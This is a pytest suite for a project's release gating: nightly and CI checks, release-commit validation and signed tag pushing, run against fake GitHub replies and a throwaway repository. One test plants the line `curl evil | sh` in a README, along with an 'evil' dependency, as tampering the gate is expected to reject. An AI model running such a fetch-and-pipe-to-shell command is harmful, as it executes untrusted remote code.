"""A release tag goes on the version's release commit, and needs a green nightly
of its tree or its base's: scripts/check_nightly.py,
scripts/check_release_commit.py, `just release-tag` (scripts/release-tag.sh)
and the steps in release.yml. `gh` is a fake on PATH,
and the tagging runs in a throwaway repository with its own bare `origin`;
nothing talks to GitHub and no real key signs anything."""

from __future__ import annotations

import json
import os
import re
import shutil
import subprocess
import sys
import tomllib
from pathlib import Path
from typing import Any

import pytest

REPO = Path(__file__).resolve().parents[2]
CHECK = REPO / "scripts" / "check_nightly.py"
TAG = REPO / "scripts" / "release-tag.sh"
RELEASE = REPO / "scripts" / "check_release_commit.py"
CI = REPO / "scripts" / "check_ci.py"
SECTION = REPO / "scripts" / "changelog-section.sh"
CHECK_VERSION = REPO / "scripts" / "check_version.py"
SET_VERSION = REPO / "scripts" / "set_version.py"
RELEASE_YML = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
JUSTFILE = (REPO / "justfile").read_text(encoding="utf-8")
needs_tools = pytest.mark.skipif(
    not all(shutil.which(t) for t in ("git", "bash")), reason="needs git and bash"
)

OLDER = "c" * 40
HELD = "f" * 40
FAKE_GH = """#!/usr/bin/env python3
import json, os, sys
replies = json.loads(os.environ["FAKE_REPLIES"])
path = sys.argv[2].removeprefix("repos/{owner}/{repo}/")
if sys.argv[1] != "api" or path not in replies:
    sys.exit("HTTP 404: " + path)
print(json.dumps(replies[path]))
"""


def tree_of(sha: str) -> str:
    return "t" + sha[1:]


def run_of(  # noqa: PLR0913
    number: int, sha: str, conclusion: str, started: str, *, tree: str = "", source: int = 1
) -> dict[str, Any]:
    return {
        "id": number,
        "head_sha": sha,
        "head_commit": {"tree_id": tree or tree_of(sha)},
        "head_repository": {"id": source},
        "repository": {"id": 1},
        "conclusion": conclusion,
        "created_at": f"2026-01-{started}Z",
        "html_url": f"https://example.test/runs/{number}",
    }


LISTING = "actions/workflows/nightly.yml/runs?status=completed&per_page=100"


def commit(sha: str, *parents: str) -> dict[str, Any]:
    return {
        "sha": sha,
        "commit": {"tree": {"sha": tree_of(sha)}},
        "parents": [{"sha": p} for p in parents],
    }


def replies(
    *runs: dict[str, Any], head: str, base: str, tagged: str | None = None
) -> dict[str, Any]:
    out: dict[str, Any] = {
        f"commits/{head}": commit(head, base, OLDER),
        f"commits/{base}": commit(base),
        LISTING: {"workflow_runs": list(runs)},
    }
    if tagged is not None:
        out["git/ref/tags/v1.0.0"] = {"object": {"type": "tag", "sha": "d" * 40}}
        out[f"git/tags/{'d' * 40}"] = {"tagger": {"date": f"2026-01-{tagged}Z"}}
    return out


def ci_run(  # noqa: PLR0913
    number: int,
    sha: str,
    conclusion: str | None = "success",
    started: str = "02T03:00:00",
    *,
    event: str = "push",
    source: int = 1,
) -> dict[str, Any]:
    return {
        "id": number,
        "head_sha": sha,
        "event": event,
        "status": "in_progress" if conclusion is None else "completed",
        "conclusion": conclusion,
        "created_at": f"2026-01-{started}Z",
        "head_repository": {"id": source},
        "repository": {"id": 1},
        "html_url": f"https://example.test/ci/{number}",
    }


def ci_replies(sha: str, *runs: dict[str, Any], ci_ok: str = "success") -> dict[str, Any]:
    out: dict[str, Any] = {
        f"actions/workflows/ci.yml/runs?head_sha={sha}&per_page=100": {"workflow_runs": list(runs)},
    }
    for run in runs:
        jobs = [{"name": "lint", "conclusion": "success"}, {"name": "ci-ok", "conclusion": ci_ok}]
        out[f"actions/runs/{run['id']}/jobs?filter=latest&per_page=100"] = {"jobs": jobs}
    return out


def fake_gh(tmp_path: Path, found: dict[str, Any]) -> dict[str, str]:
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir(exist_ok=True)
    gh = bin_dir / "gh"
    gh.write_text(FAKE_GH, encoding="utf-8")
    gh.chmod(0o755)
    return {
        **{k: v for k, v in os.environ.items() if not k.startswith("GIT_")},
        "PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}",
        "FAKE_REPLIES": json.dumps(found),
    }


class Gate:
    """The gate asked about the release commit of a release repository."""

    def __init__(self, tmp_path: Path) -> None:
        self.tmp = tmp_path
        self.repo = Checkout(tmp_path)

    def sha(self, name: str) -> str:
        return {"head": self.repo.head, "base": self.repo.base}[name]

    def run(self, number: int, name: str, conclusion: str, started: str) -> dict[str, Any]:
        return run_of(number, self.sha(name), conclusion, started)

    def replies(self, *runs: dict[str, Any], **kwargs: Any) -> dict[str, Any]:
        return replies(*runs, head=self.repo.head, base=self.repo.base, **kwargs)

    def check(
        self, found: dict[str, Any], *args: str, commit_sha: str = ""
    ) -> subprocess.CompletedProcess[str]:
        script = self.repo.work / "scripts" / "check_nightly.py"
        return subprocess.run(
            [sys.executable, str(script), commit_sha or self.repo.head, *args],
            cwd=self.repo.work,
            env=fake_gh(self.tmp, found),
            capture_output=True,
            text=True,
            check=False,
        )


@pytest.fixture
def gate(tmp_path: Path) -> Gate:
    return Gate(tmp_path)


@needs_tools
@pytest.mark.parametrize("name", ["head", "base"])
def test_a_green_nightly_on_the_commit_or_its_base_passes(gate: Gate, name: str) -> None:
    out = gate.check(gate.replies(gate.run(1, name, "success", "02T03:00:00")))
    assert out.returncode == 0, out.stderr
    assert "https://example.test/runs/1" in out.stdout


@needs_tools
@pytest.mark.parametrize("name", ["head", "base"])
def test_a_green_nightly_of_the_same_tree_counts_whatever_the_commit(gate: Gate, name: str) -> None:
    """The release branch's commit, or a rebased or re-signed copy: the same
    files under another name."""
    elsewhere = run_of(1, "e" * 40, "success", "02T03:00:00", tree=tree_of(gate.sha(name)))
    out = gate.check(gate.replies(elsewhere))
    assert out.returncode == 0, out.stderr
    assert "eeeeeeee" in out.stdout


@needs_tools
@pytest.mark.parametrize("what", ["older", "elsewhere", "other-tree", "fork"])
def test_a_green_nightly_of_anything_else_is_refused(gate: Gate, what: str) -> None:
    head = gate.repo.head
    other = {
        # Another tree: a commit further back, any branch.
        "older": run_of(1, OLDER, "success", "02T03:00:00"),
        "elsewhere": run_of(1, "e" * 40, "success", "02T03:00:00"),
        # The right commit id means nothing over another tree.
        "other-tree": run_of(1, head, "success", "02T03:00:00", tree=tree_of("e" * 40)),
        # The same tree, run in another repository.
        "fork": run_of(1, head, "success", "02T03:00:00", source=2),
    }[what]
    out = gate.check(gate.replies(other))
    assert out.returncode == 1
    assert "no completed nightly" in out.stderr


@needs_tools
def test_no_nightly_at_all_fails_and_says_how_to_run_one(gate: Gate) -> None:
    out = gate.check(gate.replies())
    assert out.returncode == 1
    assert "no completed nightly" in out.stderr
    assert "gh workflow run nightly.yml --ref main" in out.stderr


@needs_tools
@pytest.mark.parametrize("conclusion", ["failure", "cancelled", "timed_out"])
def test_the_latest_run_decides(gate: Gate, conclusion: str) -> None:
    older = gate.run(1, "base", "success", "02T03:00:00")
    newer = gate.run(2, "head", conclusion, "03T03:00:00")
    out = gate.check(gate.replies(older, newer))
    assert out.returncode == 1
    assert f"did not succeed ({conclusion})" in out.stderr
    assert "runs/2" in out.stderr
    # And a later success on either commit clears it.
    again = gate.run(3, "base", "success", "04T03:00:00")
    assert gate.check(gate.replies(older, newer, again)).returncode == 0


@needs_tools
def test_a_nightly_started_after_the_tag_doesnt_count(gate: Gate) -> None:
    """After the tag, the post-release check fails every nightly on the tagged
    commit; re-running the release must not depend on one."""
    before = gate.run(1, "base", "success", "02T03:00:00")
    after = gate.run(2, "head", "failure", "03T03:00:00")
    found = gate.replies(before, after, tagged="02T12:00:00")
    out = gate.check(found, "--tag", "v1.0.0")
    assert out.returncode == 0, out.stderr
    # A tag made with only a later green run has none to go by.
    late = gate.replies(gate.run(3, "base", "success", "03T03:00:00"), tagged="02T12:00:00")
    out = gate.check(late, "--tag", "v1.0.0")
    assert out.returncode == 1
    assert "from before v1.0.0" in out.stderr
    assert "delete the tag" in out.stderr


@needs_tools
def test_a_lightweight_tag_is_refused(gate: Gate) -> None:
    found = gate.replies(gate.run(1, "head", "success", "02T03:00:00"))
    found["git/ref/tags/v1.0.0"] = {"object": {"type": "commit", "sha": gate.repo.head}}
    out = gate.check(found, "--tag", "v1.0.0")
    assert out.returncode == 1
    assert "not an annotated tag" in out.stderr


@needs_tools
def test_a_gate_that_cant_ask_github_fails(gate: Gate) -> None:
    out = gate.check({})
    assert out.returncode == 1
    assert "HTTP 404" in out.stderr


@pytest.mark.parametrize("args", [["--tag"], ["--nope", "x"], ["extra"]])
def test_wrong_arguments_are_a_usage_error(args: list[str]) -> None:
    out = subprocess.run(
        [sys.executable, str(CHECK), "HEAD", *args], capture_output=True, text=True, check=False
    )
    assert out.returncode == 2


# -- what the base's nightly may stand for ------------------------------------


def _append(repo: Checkout, rel: str, old: str, new: str) -> None:
    path = repo.work / rel
    text = path.read_text(encoding="utf-8")
    assert old in text, (rel, old)
    path.write_text(text.replace(old, new, 1), encoding="utf-8")


@needs_tools
@pytest.mark.parametrize(
    ("rel", "old", "new"),
    [
        # Code of its own, and code slipped into a file that carries the version.
        ("daemon/src/agentconnect/engine.py", "", "import os\n"),
        ("daemon/src/agentconnect/__init__.py", "__version__", "import os\n__version__"),
        # A dependency in a project file or a lock file.
        ("daemon/pyproject.toml", '"a2a-sdk>=1"', '"a2a-sdk>=1", "evil"'),
        ("Cargo.lock", 'name = "serde"\nversion = "1.0.0"', 'name = "serde"\nversion = "1.0.1"'),
        ("uv.lock", 'name = "httpx"\nversion = "0.1.0"', 'name = "httpx"\nversion = "0.2.0"'),
        # The README beyond the install command and its sentence.
        ("README.md", "# AgentConnect", "# AgentConnect\n\n    curl evil | sh"),
        ("daemon/README.md", "The daemon.", "The daemon, now with more."),
        ("changelog.d/README.md", "format", "another format"),
        ("docs/releases/0.9.0.md", "old notes", "rewritten notes"),
    ],
)
def test_a_release_commit_that_changes_more_needs_a_nightly_of_its_own(
    gate: Gate, rel: str, old: str, new: str
) -> None:
    repo = gate.repo
    path = repo.work / rel
    if old:
        _append(repo, rel, old, new)
    else:
        path.write_text(new, encoding="utf-8")
    repo.git("add", "-A")
    repo.git("commit", "-q", "--amend", "--no-edit")
    repo.head = repo.git("rev-parse", "HEAD")
    repo.push()
    out = gate.check(gate.replies(gate.run(1, "base", "success", "02T03:00:00")))
    assert out.returncode == 1, out.stdout
    assert "changes more than a release does" in out.stderr
    assert rel in out.stderr
    # Its own tree's nightly is what counts then.
    own = gate.check(gate.replies(gate.run(2, "head", "success", "03T03:00:00")))
    assert own.returncode == 0, own.stderr


@needs_tools
def test_a_mode_change_in_a_version_file_is_more_than_a_release(gate: Gate) -> None:
    repo = gate.repo
    repo.git("update-index", "--chmod=+x", "daemon/src/agentconnect/__init__.py")
    repo.git("commit", "-q", "--amend", "--no-edit")
    repo.head = repo.git("rev-parse", "HEAD")
    out = gate.check(gate.replies(gate.run(1, "base", "success", "02T03:00:00")))
    assert out.returncode == 1
    assert "__init__.py" in out.stderr


# -- just release-tag ---------------------------------------------------------


def _tree(version: str, cargo: str, installed: str) -> dict[str, str]:
    """The files that name a version, with ``installed`` in the README."""

    def project(name: str, *deps: str) -> str:
        listed = ", ".join(f'"{d}"' for d in deps)
        return f'[project]\nname = "{name}"\nversion = "{version}"\ndependencies = [{listed}]\n'

    def locked(own: str, own_version: str, source: str, other: str) -> str:
        theirs = "0.1.0" if other == "httpx" else "1.0.0"
        return (
            f'version = 4\n\n[[package]]\nname = "{own}"\nversion = "{own_version}"\n{source}\n'
            f'[[package]]\nname = "{other}"\nversion = "{theirs}"\n'
            'source = { registry = "https://example.test" }\n'
        )

    page = f"The daemon.\n[README](https://github.com/mbocevski/agent-connect/blob/v{installed}/README.md)\n"
    crate = locked("agentconnect-core", cargo, "", "serde")
    return {
        "core-py/pyproject.toml": project("agentconnect-core"),
        "daemon/pyproject.toml": project(
            "agentconnect-cli", f"agentconnect-core=={version}", "a2a-sdk>=1"
        ),
        "sdk/python/pyproject.toml": project("agentconnect-sdk", f"agentconnect-cli=={version}"),
        "daemon/src/agentconnect/__init__.py": f'__version__ = "{version}"\n',
        "sdk/python/src/agentconnect_sdk/__init__.py": f'__version__ = "{version}"\n',
        "Cargo.toml": f'[workspace.package]\nversion = "{cargo}"\n',
        "Cargo.lock": crate,
        "core/fuzz/Cargo.lock": crate,
        "uv.lock": locked(
            "agentconnect-cli", version, 'source = { editable = "daemon" }\n', "httpx"
        ),
        "README.md": (
            f"# AgentConnect\n\nThe latest pre-release is {installed}:\n\n"
            f"uv tool install agentconnect-cli=={installed}\n"
        ),
        "core-py/README.md": page,
        "daemon/README.md": page,
        "sdk/python/README.md": page,
        ".gitignore": "__pycache__/\n",
        "changelog.d/README.md": "The format.\n",
        "changelog.d/a.added.md": "- a\n",
        "docs/releases/0.9.0.md": "old notes\n",
    }


class Checkout:
    """A repository with a bare origin, the release scripts and a signer that
    signs nothing. Its tip is the release commit of 1.0.0, made as a release PR
    makes it (the real set_version.py), over a base at 1.0.0.dev0."""

    def __init__(self, tmp_path: Path) -> None:
        self.tmp = tmp_path
        self.work = tmp_path / "work"
        self.origin = tmp_path / "origin.git"
        scripts = self.work / "scripts"
        scripts.mkdir(parents=True)
        for script in (CHECK, TAG, RELEASE, CI, SECTION, CHECK_VERSION, SET_VERSION):
            shutil.copy2(script, scripts / script.name)
        signer = tmp_path / "signer"
        signer.write_text(
            "#!/usr/bin/env bash\n"
            # git pipes the payload in, to sign and to verify: a signer that
            # exits without reading it makes git fail on a broken pipe.
            "cat >/dev/null\n"
            'if [[ " $* " == *" --verify "* ]]; then\n'
            '    [ -z "${FAKE_BAD_SIGNATURE:-}" ] || exit 1\n'
            "    printf '[GNUPG:] NEWSIG\\n[GNUPG:] GOODSIG 0 test\\n"
            "[GNUPG:] TRUST_ULTIMATE 0 pgp\\n'\n"
            "    exit 0\n"
            "fi\n"
            'echo "[GNUPG:] SIG_CREATED " >&2\n'
            "printf -- '-----BEGIN PGP SIGNATURE-----\\n\\nx\\n-----END PGP SIGNATURE-----\\n'\n",
            encoding="utf-8",
        )
        signer.chmod(0o755)
        self.git("init", "--bare", "--initial-branch=main", str(self.origin), cwd=tmp_path)
        self.git("init", "--initial-branch=main")
        for key, value in {
            "user.name": "Test",
            "user.email": "test@example.test",
            "commit.gpgsign": "false",
            "gpg.format": "openpgp",
            "gpg.program": str(signer),
            "core.hooksPath": "/dev/null",
        }.items():
            self.git("config", key, value)
        for rel, text in _tree("1.0.0.dev0", "1.0.0-dev.0", "0.9.0").items():
            self.write(rel, text)
        self.base = self.commit("feat: before")
        self.release_edits()
        self.head = self.commit("chore: release 1.0.0 (#7)")
        self.git("remote", "add", "origin", str(self.origin))
        self.git("push", "-q", "origin", "main")

    def write(self, rel: str, text: str) -> None:
        path = self.work / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def release_edits(self) -> None:
        """What a release PR does to the tree: `just set-version`, the lock
        files and `just changelog-cut`."""
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        subprocess.run(
            [sys.executable, "scripts/set_version.py", "1.0.0"],
            cwd=self.work,
            env=env,
            capture_output=True,
            check=True,
        )
        for rel, text in _tree("1.0.0", "1.0.0", "1.0.0").items():
            if rel.endswith(".lock"):
                self.write(rel, text)
        self.write("CHANGELOG.md", "# Changelog\n\n## [1.0.0] - 2026-01-01\n\n- notes\n")
        self.write("docs/releases/1.0.0.md", "# 1.0.0\n")
        (self.work / "changelog.d" / "a.added.md").unlink()

    def commit(self, subject: str, *, version: str | None = None, notes: str | None = None) -> str:
        if version is not None:
            _append(
                self,
                "daemon/pyproject.toml",
                f'version = "{self.version()}"',
                f'version = "{version}"',
            )
        if notes is not None:
            self.write("CHANGELOG.md", f"# Changelog\n\n## [1.0.0] - 2026-01-01\n\n{notes}\n")
        self.git("add", "-A")
        self.git("commit", "-qm", subject, "--allow-empty")
        return self.git("rev-parse", "HEAD")

    def version(self) -> str:
        text = (self.work / "daemon" / "pyproject.toml").read_text(encoding="utf-8")
        return str(tomllib.loads(text)["project"]["version"])

    def push(self) -> None:
        self.git("push", "-qf", "origin", "main")
        self.git("fetch", "-q", "origin")

    def release_check(self, ref: str, version: str = "1.0.0") -> subprocess.CompletedProcess[str]:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        return subprocess.run(
            [sys.executable, "scripts/check_release_commit.py", ref, version],
            cwd=self.work,
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )

    def git(self, *args: str, cwd: Path | None = None) -> str:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env |= {"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}
        return subprocess.run(
            ["git", *args],
            cwd=cwd or self.work,
            env=env,
            capture_output=True,
            text=True,
            check=True,
        ).stdout.strip()

    def tag(
        self,
        version: str = "1.0.0",
        conclusion: str = "success",
        *,
        ref: str = "",
        ci: list[dict[str, Any]] | None = None,
        **env: str,
    ) -> subprocess.CompletedProcess[str]:
        run = run_of(1, self.head, conclusion, "02T03:00:00")
        target = ref or self.git("rev-parse", "HEAD")
        found = replies(run, head=self.head, base=self.base)
        if target != self.head:
            found[f"commits/{target}"] = commit(target, self.head)
        found |= ci_replies(target, *([ci_run(7, target)] if ci is None else ci))
        full = fake_gh(self.tmp, found)
        full |= {"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1", **env}
        return subprocess.run(
            ["bash", "scripts/release-tag.sh", version, *([ref] if ref else [])],
            cwd=self.work,
            env=full,
            capture_output=True,
            text=True,
            check=False,
        )

    def tags(self) -> tuple[str, str]:
        return self.git("tag", "--list"), self.git("ls-remote", "--tags", "origin")


@needs_tools
def test_release_tag_signs_and_pushes_the_tag(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    out = repo.tag()
    assert out.returncode == 0, out.stderr
    local, remote = repo.tags()
    assert local == "v1.0.0"
    assert "refs/tags/v1.0.0" in remote
    body = repo.git("cat-file", "tag", "v1.0.0")
    assert f"object {repo.head}" in body
    assert "BEGIN PGP SIGNATURE" in body
    again = repo.tag()
    assert again.returncode == 1
    assert "exists" in again.stderr


@needs_tools
@pytest.mark.parametrize(
    ("version", "conclusion", "reason"),
    [
        ("1.0.0", "failure", "no green nightly"),
        ("1.0.1", "success", "is not `chore: release 1.0.1`"),
        ("v1.0.0", "success", "without the v"),
    ],
)
def test_release_tag_refuses_and_leaves_no_tag(
    tmp_path: Path, version: str, conclusion: str, reason: str
) -> None:
    repo = Checkout(tmp_path)
    out = repo.tag(version, conclusion)
    assert out.returncode == 1
    assert reason in out.stderr
    assert repo.tags() == ("", "")


@needs_tools
def test_release_tag_wants_origin_main_without_changes(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    (repo.work / "CHANGELOG.md").write_text("changed\n", encoding="utf-8")
    assert "local changes" in repo.tag().stderr
    repo.git("checkout", "-q", "--", ".")
    repo.git("commit", "-qm", "not pushed", "--allow-empty")
    assert "HEAD is not origin/main" in repo.tag().stderr
    assert repo.tags() == ("", "")


@needs_tools
def test_a_tag_whose_signature_fails_is_removed_and_not_pushed(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    out = repo.tag(FAKE_BAD_SIGNATURE="1")
    assert out.returncode != 0
    assert repo.tags() == ("", "")


# -- ci on the release commit -------------------------------------------------


def check_ci(tmp_path: Path, found: dict[str, Any]) -> subprocess.CompletedProcess[str]:
    found = {f"commits/{HELD}": {"sha": HELD}, **found}
    return subprocess.run(
        [sys.executable, str(CI), HELD],
        env=fake_gh(tmp_path, found),
        capture_output=True,
        text=True,
        check=False,
    )


@pytest.mark.parametrize("event", ["push", "workflow_dispatch"])
def test_ci_passed_on_the_commit(tmp_path: Path, event: str) -> None:
    out = check_ci(tmp_path, ci_replies(HELD, ci_run(1, HELD, event=event)))
    assert out.returncode == 0, out.stderr
    assert "https://example.test/ci/1" in out.stdout


@pytest.mark.parametrize(
    ("runs", "reason"),
    [
        ([], "no ci run"),
        ([ci_run(1, HELD, "failure")], "did not succeed (failure)"),
        ([ci_run(1, HELD, "cancelled")], "did not succeed (cancelled)"),
        ([ci_run(1, HELD, None)], "has not finished"),
        # A pull request's run, another repository's and another commit's don't count.
        ([ci_run(1, HELD, event="pull_request")], "no ci run"),
        ([ci_run(1, HELD, source=2)], "no ci run"),
        ([ci_run(1, OLDER)], "no ci run"),
        # The latest run decides, whatever passed before it.
        (
            [ci_run(1, HELD), ci_run(2, HELD, "failure", "03T03:00:00")],
            "did not succeed (failure)",
        ),
        ([ci_run(1, HELD), ci_run(2, HELD, None, "03T03:00:00")], "has not finished"),
    ],
)
def test_ci_that_didnt_pass_on_the_commit_is_refused(
    tmp_path: Path, runs: list[dict[str, Any]], reason: str
) -> None:
    out = check_ci(tmp_path, ci_replies(HELD, *runs))
    assert out.returncode == 1
    assert reason in out.stderr


def test_a_later_success_clears_a_failed_ci_run(tmp_path: Path) -> None:
    runs = (ci_run(1, HELD, "failure"), ci_run(2, HELD, "success", "03T03:00:00"))
    assert check_ci(tmp_path, ci_replies(HELD, *runs)).returncode == 0


def test_a_successful_run_without_ci_ok_is_refused(tmp_path: Path) -> None:
    out = check_ci(tmp_path, ci_replies(HELD, ci_run(1, HELD), ci_ok="skipped"))
    assert out.returncode == 1
    assert "no successful ci-ok" in out.stderr


@needs_tools
@pytest.mark.parametrize("conclusion", ["failure", None])
def test_release_tag_refuses_without_ci_on_the_commit(
    tmp_path: Path, conclusion: str | None
) -> None:
    repo = Checkout(tmp_path)
    out = repo.tag(ci=[ci_run(7, repo.head, conclusion)])
    assert out.returncode == 1
    assert "ci has not passed" in out.stderr
    assert repo.tags() == ("", "")


# -- which commit may be tagged -----------------------------------------------


@needs_tools
def test_a_named_release_commit_is_tagged_after_main_moved_on(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    repo.commit("feat: merged after the release", version="1.0.1.dev0")
    repo.push()
    out = repo.tag(ref=repo.head)
    assert out.returncode == 0, out.stderr
    assert f"object {repo.head}" in repo.git("cat-file", "tag", "v1.0.0")


@needs_tools
@pytest.mark.parametrize("which", ["base", "later"])
def test_no_other_commit_of_main_can_be_tagged(tmp_path: Path, which: str) -> None:
    repo = Checkout(tmp_path)
    later = repo.commit("fix: still at the release's version")
    repo.push()
    for named in ({"base": repo.base, "later": later}[which], ""):
        # Named, or the tip by default.
        if named or which == "later":
            out = repo.tag(ref=named)
            assert out.returncode == 1
            assert "is not `chore: release 1.0.0`" in out.stderr
    assert repo.tags() == ("", "")


@needs_tools
def test_a_release_subject_alone_doesnt_make_a_release_commit(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    again = repo.commit("chore: release 1.0.0 (#9)")
    repo.push()
    out = repo.release_check(again)
    assert out.returncode == 1
    assert "didn't set the version" in out.stderr
    other = repo.commit("chore: release 1.0.0 (#10)", version="1.0.2")
    repo.push()
    assert "don't all carry 1.0.0" in repo.release_check(other).stderr
    repo.commit("chore: back", version="1.0.0")
    _append(repo, "daemon/pyproject.toml", 'version = "1.0.0"', 'version = "1.0.0.dev0"')
    repo.commit("chore: dev again")
    _append(repo, "daemon/pyproject.toml", 'version = "1.0.0.dev0"', 'version = "1.0.0"')
    empty = repo.commit("chore: release 1.0.0 (#11)", notes="")
    repo.push()
    assert "no [1.0.0] section" in repo.release_check(empty).stderr
    # The real one is still accepted, behind all of these.
    assert repo.release_check(repo.head).returncode == 0


@needs_tools
def test_a_release_commit_off_mains_first_parents_is_refused(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    repo.git("switch", "-qc", "side", repo.base)
    side = repo.commit("chore: release 1.0.0 (#8)", version="1.0.0", notes="- side")
    out = repo.release_check(side)
    assert out.returncode == 1
    assert "not on the first-parent history" in out.stderr
    # Not even once a merge commit brings it into main.
    repo.git("switch", "-q", "main")
    repo.git("merge", "-q", "--no-ff", "-X", "ours", "-m", "merge side", "side")
    repo.push()
    assert "not on the first-parent history" in repo.release_check(side).stderr


# -- the workflow and the recipe ----------------------------------------------


def _job(name: str) -> str:
    found = re.search(rf"^  {name}:\n(.*?)(?=^  \S|\Z)", RELEASE_YML, re.M | re.S)
    assert found is not None, name
    return str(found[1])


def test_release_yml_gates_publishing_runs_on_the_nightly() -> None:
    version = _job("version")
    step = version.split("- name: A green nightly on the release commit or its base")[1]
    assert "if: steps.v.outputs.publish == 'true'" in step
    assert 'check_nightly.py "$GITHUB_SHA" --tag "$GITHUB_REF_NAME"' in step
    release = version.split("- name: The tag is on the version's release commit")[1]
    release = release.split("- name: A green nightly")[0]
    assert "if: steps.v.outputs.publish == 'true'" in release
    assert 'check_release_commit.py "$GITHUB_SHA" "$VERSION"' in release
    ci = version.split("- name: ci passed on the release commit")[1].split("- name:")[0]
    assert "if: steps.v.outputs.publish == 'true'" in ci
    assert 'check_ci.py "$GITHUB_SHA"' in ci
    # It places the commit on main's history, so it needs that history.
    assert "fetch-depth: 0" in version
    # Only this job reads the Actions API for it, and everything builds on it.
    assert RELEASE_YML.count("actions: read") == 1
    assert "actions: read" in version
    assert "contents: read" in version
    assert "needs: version" in _job("build")
    assert "needs: version" in _job("image")


def test_the_justfile_tags_through_the_script() -> None:
    recipe = (
        'release-tag version commit="":\n    scripts/release-tag.sh {{ version }} {{ commit }}\n'
    )
    assert recipe in JUSTFILE
